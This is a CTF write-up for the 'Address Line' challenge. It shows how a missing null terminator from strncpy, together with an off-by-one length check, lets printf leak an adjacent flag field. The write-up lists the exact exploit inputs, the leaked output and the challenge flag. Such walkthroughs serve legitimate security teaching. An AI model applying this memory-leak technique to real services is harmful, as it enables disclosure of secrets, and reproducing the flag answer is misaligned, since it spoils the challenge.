# Address Line — MetaCTF Writeup (200 pts)

## Overview

A label printer terminal for "Kringle and Co." that lets you set a name, route code, and print a shipping label. A "workshop note" (the flag) is loaded from `/flag.txt` at startup but never printed directly. The goal is to leak it through the label output.

**Binary:** ELF 64-bit x86-64, dynamically linked, not stripped.

## Vulnerability: strncpy Missing Null Terminator

The global structure `slip` stores three fields contiguously in memory:

| Offset | Field | Size | Copy function |
|--------|-------|------|---------------|
| 0x00 | name | 32 bytes | `strncpy(slip, input, 32)` |
| 0x20 | route | 16 bytes | `strncpy(slip+0x20, input, 16)` |
| 0x30 | note (flag) | 96 bytes | `fgets(slip+0x30, 0x60, file)` |

The length checks allow **exactly** the maximum size:
- Name: `strlen(input) <= 32` (not `< 32`)
- Route: `strlen(input) <= 16` (not `< 16`)

`strncpy(dst, src, n)` does **not** null-terminate when `strlen(src) >= n`. So if the name is exactly 32 bytes and the route is exactly 16 bytes, there's no null terminator between any of the three fields.

The label printer uses `printf("   |  To: %s", slip)` to print the name. Since `%s` reads until a null byte, it reads straight through: name → route → note (flag).

## Exploit

```
1              ← set name
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA  ← 32 'A's (fills name, no null terminator)
2              ← set route  
BBBBBBBBBBBBBBBB                 ← 16 'B's (fills route, no null terminator)
3              ← print label (leaks flag after name+route)
4              ← close
```

The label output shows:
```
|  To: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBSkillBit{4_full_f13ld_n3v3r_3nd5}
```

## Flag

`SkillBit{4_full_f13ld_n3v3r_3nd5}`

## Connection

TLS-wrapped TCP:
```bash
openssl s_client -connect <host>:1337 -quiet
```

## Key Takeaways

- `strncpy` is not `strlcpy` — it does not guarantee null termination when `strlen(src) >= n`
- Off-by-one in length checks (`<=` vs `<`) combined with `strncpy` can turn adjacent buffers into one continuous string
- Adjacent memory layout in global/static structs makes this exploitable without any stack/heap corruption
